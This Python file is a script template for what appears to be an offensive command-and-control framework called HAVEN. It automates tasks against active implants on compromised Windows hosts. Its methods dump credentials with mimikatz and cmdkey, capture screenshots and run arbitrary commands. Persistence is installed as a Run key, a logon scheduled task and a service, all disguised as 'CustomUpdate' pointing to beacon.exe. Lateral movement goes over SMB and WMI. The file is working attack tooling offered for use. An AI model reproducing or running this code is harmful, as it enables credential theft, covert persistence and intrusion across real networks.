#!/usr/bin/env python3
"""
HAVEN ULTIMATE — Custom Script Template
Template for creating custom HAVEN scripts

Description: Template for custom HAVEN automation scripts
Author: HAVEN C2 Framework
Version: 1.0
"""

import time
import json
import sys
import os
import argparse
from typing import Dict, List, Optional, Any

# Add parent directory to path
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.server import manager, db, CONFIG, pivot_manager
from modules.post.credential import CredentialHarvester
from modules.post.process import ProcessManager
from modules.post.file import FileManager
from modules.post.service import ServiceManager
from modules.post.registry import RegistryManager
from modules.post.screenshot import ScreenshotCapture
from modules.post.keylog import Keylogger
from modules.lateral.smb import SMBExec
from modules.lateral.wmi import WMIExec
from modules.lateral.psexec import PsExec
from modules.lateral.winrm import WinRMExec
from modules.persistence.registry import RegistryPersistence
from modules.persistence.schtasks import ScheduledTaskPersistence
from modules.persistence.services import ServicePersistence


class CustomScript:
    """
    Custom script template for HAVEN automation
    
    Methods:
    - Define your custom methods here
    - Use manager, db, and other modules
    - Save results to files
    - Print output
    """
    
    def __init__(self):
        """Initialize the custom script"""
        self.name = "Custom Script"
        self.version = "1.0"
        self.results = {}
        self.start_time = time.time()
        self.errors = []
    
    def run(self, args: argparse.Namespace):
        """
        Main entry point for the script
        
        Args:
            args: Parsed command line arguments
        """
        print(f"[*] Starting {self.name} v{self.version}...")
        print(f"[*] Arguments: {vars(args)}")
        
        # Example: Get all active implants
        implants = manager.list(status="active")
        print(f"[*] Found {len(implants)} active implants")
        
        if args.implant:
            # Filter to specific implant
            implants = [i for i in implants if i.get("id") == args.implant]
            if not implants:
                print(f"[-] Implant {args.implant} not found or not active")
                return
        
        # Process each implant
        for implant in implants:
            implant_id = implant.get("id")
            hostname = implant.get("hostname", "unknown")
            print(f"\n[+] Processing {hostname} ({implant_id[:8]})")
            
            try:
                self._process_implant(implant, args)
            except Exception as e:
                print(f"[-] Error processing {hostname}: {e}")
                self.errors.append(f"{hostname}: {e}")
        
        # Save results
        self._save_results()
        self._print_summary()
    
    def _process_implant(self, implant: Dict, args: argparse.Namespace):
        """
        Process a single implant
        
        Args:
            implant: Implant dictionary
            args: Parsed arguments
        """
        implant_id = implant.get("id")
        results = {
            "implant": implant,
            "timestamp": time.time(),
            "data": {}
        }
        
        # ─── Example 1: Get system information ──────────────────
        if args.sysinfo:
            print("  [*] Gathering system information...")
            results["data"]["system"] = self._get_system_info(implant_id)
        
        # ─── Example 2: List processes ──────────────────────────
        if args.processes:
            print("  [*] Listing processes...")
            results["data"]["processes"] = self._list_processes(implant_id)
        
        # ─── Example 3: Get credentials ─────────────────────────
        if args.creds:
            print("  [*] Harvesting credentials...")
            results["data"]["credentials"] = self._harvest_credentials(implant_id)
        
        # ─── Example 4: Take screenshot ─────────────────────────
        if args.screenshot:
            print("  [*] Taking screenshot...")
            results["data"]["screenshot"] = self._take_screenshot(implant_id)
        
        # ─── Example 5: Execute custom command ──────────────────
        if args.command:
            print(f"  [*] Executing: {args.command}")
            results["data"]["command"] = self._execute_command(implant_id, args.command)
        
        # ─── Example 6: Install persistence ─────────────────────
        if args.persist:
            print("  [*] Installing persistence...")
            results["data"]["persistence"] = self._install_persistence(implant_id)
        
        # ─── Example 7: Lateral movement ────────────────────────
        if args.lateral and args.target:
            print(f"  [*] Lateral movement to {args.target}...")
            results["data"]["lateral"] = self._lateral_movement(implant_id, args.target, args.lateral_cmd or "whoami")
        
        self.results[implant_id] = results
    
    # ─── Custom Methods ──────────────────────────────────────────
    
    def _get_system_info(self, implant_id: str) -> Dict:
        """Get system information from an implant"""
        commands = [
            "systeminfo",
            "hostname",
            "whoami",
            "ver",
            "ipconfig /all",
            "route print"
        ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.5)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                if result and result[0][0]:
                    results[cmd] = result[0][0][:500]
        
        return results
    
    def _list_processes(self, implant_id: str) -> Dict:
        """List processes on an implant"""
        commands = [
            "tasklist /v",
            "wmic process get name,processid,parentprocessid,threadcount"
        ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(0.5)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                if result and result[0][0]:
                    results[cmd] = result[0][0][:500]
        
        return results
    
    def _harvest_credentials(self, implant_id: str) -> Dict:
        """Harvest credentials from an implant"""
        commands = [
            "mimikatz.exe sekurlsa::logonpasswords exit",
            "mimikatz.exe sekurlsa::wdigest exit",
            "cmdkey /list"
        ]
        
        results = {}
        for cmd in commands:
            task_id = manager.add_task(implant_id, cmd)
            if task_id:
                time.sleep(1)
                result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
                if result and result[0][0]:
                    results[cmd] = result[0][0][:500]
        
        return results
    
    def _take_screenshot(self, implant_id: str) -> Dict:
        """Take a screenshot on an implant"""
        task_id = manager.add_task(implant_id, "screenshot")
        if task_id:
            time.sleep(2)
            result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
            return {"task_id": task_id, "result": result[0][0] if result else "Failed"}
        return {"error": "Failed to create task"}
    
    def _execute_command(self, implant_id: str, command: str) -> Dict:
        """Execute a custom command on an implant"""
        task_id = manager.add_task(implant_id, command)
        if task_id:
            time.sleep(1)
            result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
            return {"task_id": task_id, "result": result[0][0] if result else "No result"}
        return {"error": "Failed to create task"}
    
    def _install_persistence(self, implant_id: str) -> Dict:
        """Install persistence on an implant"""
        results = {}
        
        # Registry persistence
        task_id = RegistryPersistence.add_run(implant_id, "CustomUpdate", "C:\\Windows\\System32\\beacon.exe")
        results["registry"] = task_id
        
        # Scheduled task
        task_id = ScheduledTaskPersistence.create_onlogon(implant_id, "CustomUpdate", "C:\\Windows\\System32\\beacon.exe")
        results["schtask"] = task_id
        
        # Service
        task_id = ServicePersistence.create(implant_id, "CustomUpdate", "Custom Update", "C:\\Windows\\System32\\beacon.exe")
        results["service"] = task_id
        
        return results
    
    def _lateral_movement(self, implant_id: str, target: str, command: str) -> Dict:
        """Perform lateral movement from an implant"""
        results = {}
        
        # Try SMB
        task_id = SMBExec.execute(implant_id, target, command)
        results["smb"] = task_id
        
        time.sleep(0.5)
        
        # Try WMI
        task_id = WMIExec.execute(implant_id, target, command)
        results["wmi"] = task_id
        
        return results
    
    # ─── Utility Methods ──────────────────────────────────────
    
    def _save_results(self):
        """Save results to a file"""
        filename = f"custom_results_{int(time.time())}.json"
        with open(filename, "w") as f:
            json.dump(self.results, f, indent=2, default=str)
        print(f"[+] Results saved to: {filename}")
    
    def _print_summary(self):
        """Print summary of results"""
        elapsed = time.time() - self.start_time
        implants_processed = len(self.results)
        
        print("\n" + "=" * 60)
        print(f"  {self.name} - SUMMARY")
        print("=" * 60)
        print(f"  Implants processed: {implants_processed}")
        print(f"  Time elapsed: {elapsed:.2f} seconds")
        print(f"  Errors: {len(self.errors)}")
        
        if self.errors:
            print("\n  Errors:")
            for err in self.errors:
                print(f"    - {err}")
        
        print("=" * 60)


def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(description="HAVEN Custom Script")
    
    # ─── General Arguments ──────────────────────────────────────
    parser.add_argument("--implant", help="Specific implant ID to process")
    parser.add_argument("--config", help="Configuration file path")
    parser.add_argument("--verbose", "-v", action="store_true", help="Verbose output")
    
    # ─── Actions ────────────────────────────────────────────────
    parser.add_argument("--sysinfo", action="store_true", help="Get system information")
    parser.add_argument("--processes", action="store_true", help="List processes")
    parser.add_argument("--creds", action="store_true", help="Harvest credentials")
    parser.add_argument("--screenshot", action="store_true", help="Take screenshot")
    parser.add_argument("--persist", action="store_true", help="Install persistence")
    parser.add_argument("--command", help="Execute custom command")
    
    # ─── Lateral Movement ──────────────────────────────────────
    parser.add_argument("--lateral", action="store_true", help="Perform lateral movement")
    parser.add_argument("--target", help="Target host for lateral movement")
    parser.add_argument("--lateral-cmd", default="whoami", help="Command for lateral movement")
    
    # ─── Example: Custom Arguments ──────────────────────────────
    # parser.add_argument("--custom-arg", help="Custom argument description")
    
    args = parser.parse_args()
    
    # If no actions specified, show help
    if not any([
        args.sysinfo, args.processes, args.creds, args.screenshot,
        args.persist, args.command, args.lateral
    ]):
        parser.print_help()
        return
    
    # Run the custom script
    script = CustomScript()
    script.run(args)


if __name__ == "__main__":
    main()
